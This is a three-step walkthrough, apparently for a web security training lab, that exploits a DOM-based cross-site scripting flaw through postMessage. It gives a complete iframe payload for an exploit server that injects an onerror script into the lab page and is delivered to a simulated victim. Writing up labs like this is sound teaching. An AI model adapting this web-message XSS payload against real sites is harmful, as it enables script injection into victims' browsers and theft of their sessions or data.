1. Notice that the home page contains an `addEventListener()` call that listens for a web message.
2. Go to the exploit server and add the following `iframe` to the body. Remember to add your own lab ID:
    
    `<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=1 onerror=print()>','*')">`
3. Store the exploit and deliver it to the victim.